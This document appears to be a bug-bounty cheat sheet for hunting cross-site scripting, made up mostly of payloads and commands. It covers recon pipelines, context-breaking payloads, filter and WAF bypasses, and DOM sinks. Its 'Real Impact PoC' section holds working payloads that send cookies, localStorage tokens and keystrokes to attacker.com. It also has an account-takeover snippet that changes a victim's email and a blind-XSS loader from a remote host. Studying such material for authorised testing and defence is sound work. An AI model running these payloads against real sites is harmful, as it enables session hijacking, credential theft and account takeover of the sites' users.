# Hunt: Cross-Site Scripting (XSS)

## Vulnerability Classes

| Type | Where | Impact |
|------|-------|--------|
| Reflected | URL params, search, error pages | Session hijack, phishing |
| Stored | Comments, profiles, messages | Persistent account takeover |
| DOM-based | Client-side JS processing | Same as reflected |
| Blind | Contact forms, support tickets | Admin panel compromise |
| Self-XSS | Only triggers for victim | Low (unless CSRF-chained) |

## Recon for XSS

```bash
# Find all reflection points
echo "target.com" | gau | grep "=" | uro | qsreplace '"><svg onload=alert(1)>' | \
  httpx -silent -mc 200 -mr 'onload=alert'

# Collect all parameters
echo "target.com" | paramspider -d target.com | grep "="

# Find JS files for DOM sinks
katana -u https://target.com -jc | grep "\.js" | \
  xargs -I{} curl -sk {} | grep -E "innerHTML|outerHTML|document\.write|eval\(|setTimeout"
```

## Priority Injection Points

1. **Search boxes** — usually reflected
2. **Error messages** — input reflected in 404/500
3. **User profile fields** — name, bio, URL fields (stored)
4. **Comment/message systems** — stored XSS jackpot
5. **Redirect parameters** — `?next=`, `?url=`, `?redirect=`
6. **File upload names** — filename reflected in response
7. **HTTP headers** — User-Agent, Referer, X-Forwarded-For reflected in logs/pages
8. **JSON responses** — if reflected in HTML context

## Testing Approach

### Step 1: Identify Reflection
Send a unique string first, never an alert payload:
```
canary123argus
```
Search the response. Where does it appear? In what HTML context?

### Step 2: Break the Context
Based on context, determine what to break out of:

| Context | Test | Payload |
|---------|------|---------|
| HTML body | `<h1>INPUT</h1>` | `<svg onload=alert(1)>` |
| HTML attribute | `<input value="INPUT">` | `"><svg onload=alert(1)>` |
| JS string | `var x = "INPUT"` | `";alert(1)//` |
| JS string (single) | `var x = 'INPUT'` | `';alert(1)//` |
| URL | `href="INPUT"` | `javascript:alert(1)` |
| Inside `<script>` | `//INPUT` | Newline + `alert(1)` |

### Step 3: Bypass Filters

**When basic payloads fail:**
```javascript
// Case variation
<ScRiPt>alert(1)</sCrIpT>

// Encoding
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
<img src=x onerror=alert(1)>

// Without parentheses
<img src=x onerror=alert`1`>

// Without script tags
<svg onload=alert(1)>
<iframe onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>

// HTML entity bypass
&lt;script&gt;alert(1)&lt;/script&gt;  // won't work but try decoding

// Double encoding
%253Cscript%253E

// Null byte injection
<scr\x00ipt>alert(1)</scr\x00ipt>

// Comment bypass
<sc<!---->ript>alert(1)</sc<!---->ript>

// Template literals
${alert(1)}   // in Angualr/Vue/template contexts
{{constructor.constructor('alert(1)')()}}  // AngularJS sandbox escape
```

### Step 4: Real Impact PoC

For the report, demonstrate actual impact — not just `alert(1)`:

**Cookie theft:**
```javascript
<svg onload="fetch('https://attacker.com/steal?c='+document.cookie)">
```

**Session token exfil:**
```javascript
<svg onload="
  var xhr=new XMLHttpRequest();
  xhr.open('GET','https://attacker.com/?token='+localStorage.getItem('token'));
  xhr.send()
">
```

**Keylogger (for PoC only):**
```javascript
<svg onload="document.onkeypress=function(e){fetch('https://attacker.com/k?k='+e.key)}">
```

**Account takeover via CSRF + XSS:**
```javascript
// Change email
fetch('/api/account/email', {method:'POST',
  body:JSON.stringify({email:'attacker@evil.com'}),
  headers:{'Content-Type':'application/json'}
})
```

## Blind XSS

For forms that submit to admin/support:
- Use XSS Hunter (`xsshunter.com`) or Canarytokens
- Payload: `"><script src=https://xsshunter.com/YOUR_ID></script>`
- Test all fields: name, subject, message, metadata

## Tools

```bash
# Automated scanning
dalfox url "https://target.com/search?q=FUZZ" --blind https://xss.yourdomain.com
dalfox file params.txt --worker 20

# With Burp Suite
# Intruder → payload: XSS polyglot list
# Active scan → XSS

# Nuclei templates
nuclei -u https://target.com -t nuclei-templates/vulnerabilities/xss/
```

## DOM XSS Sinks to Search

```javascript
// Critical sinks
innerHTML =
outerHTML =
document.write(
document.writeln(
eval(
setTimeout(
setInterval(
Function(
$.html(
$(  // jQuery with user input

// URL-based sinks
location =
location.href =
location.replace(
location.assign(

// Script creation
document.createElement('script')
```

## WAF Bypass Techniques

```
# Cloudflare bypass attempts
<svg/onload=alert(1)>
<svg	onload=alert(1)>  (tab instead of space)
<svgonload=alert(1)>
%0a<svg onload=alert(1)>

# Akamai bypass
<a href="javas%09cript:alert(1)">click</a>

# Generic
<img src=1 onerror=alert(1) />
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Stored XSS on admin panel | Critical |
| Stored XSS on user profile (viewed by others) | High |
| Reflected XSS requiring user interaction | Medium |
| Self-XSS only | Low/Informational |
| XSS in email template | High |
| Blind XSS → admin panel compromise | Critical |
